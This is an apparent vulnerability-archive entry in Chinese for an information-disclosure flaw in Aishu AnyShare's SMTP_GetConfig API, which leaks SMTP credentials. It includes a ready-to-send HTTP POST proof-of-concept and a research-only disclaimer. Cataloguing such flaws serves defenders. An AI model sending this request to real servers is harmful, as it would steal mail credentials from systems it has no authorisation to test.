---
title: 爱数 AnyShare /api/ShareMgnt/SMTP_GetConfig 信息泄露漏洞
cve: ''
severity: 严重
type: 信息泄露
vendor: ''
product: 爱数AnyShare
published: '2025-01-17'
poc: Public
language: http
source: https://gobysec.net/updates#Aishu
biupoc_url: https://poc.biu.life/ti/7ttX_JcmhI6uQACtSnhDeAHq3om9CtKFKbkbi2ErG4fo24zoJpbJGi_tUVZ9f88yuhx43DMEW9rw05tuAFHxgcZuYi2t70UlfzkzYUs5438RNeoZwJV5
references:
- https://www.cnblogs.com/0neOr2eR0/p/18712687
- https://cn-sec.com/archives/3596471.html
- https://mp.weixin.qq.com/s/KoAku-zy10RkwyMQVUuv6g
---

# 爱数 AnyShare /api/ShareMgnt/SMTP_GetConfig 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7ttX_JcmhI6uQACtSnhDeAHq3om9CtKFKbkbi2ErG4fo24zoJpbJGi_tUVZ9f88yuhx43DMEW9rw05tuAFHxgcZuYi2t70UlfzkzYUs5438RNeoZwJV5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：信息泄露
- **影响产品**：爱数AnyShare
- **收录日期**：2025-01-17
- **PoC 状态**：Public

## 描述

爱数AnyShare的SMTP_GetConfig接口存在信息泄露漏洞。攻击者可以通过该接口获取到敏感的配置信息，例如SMTP服务器的用户名和密码等。攻击者通过构造特殊URL地址，读取系统敏感信息。

## PoC

```http
POST /api/ShareMgnt/SMTP_GetConfig HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 2
Content-Type: application/json

{}
```

独立文件：[`pocs/2025/2025_爱数-anyshare-api-sharemgnt-smtp-getconfig-信息泄露漏洞.http`](../../pocs/2025/2025_爱数-anyshare-api-sharemgnt-smtp-getconfig-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Aishu
- https://www.cnblogs.com/0neOr2eR0/p/18712687
- https://cn-sec.com/archives/3596471.html
- https://mp.weixin.qq.com/s/KoAku-zy10RkwyMQVUuv6g
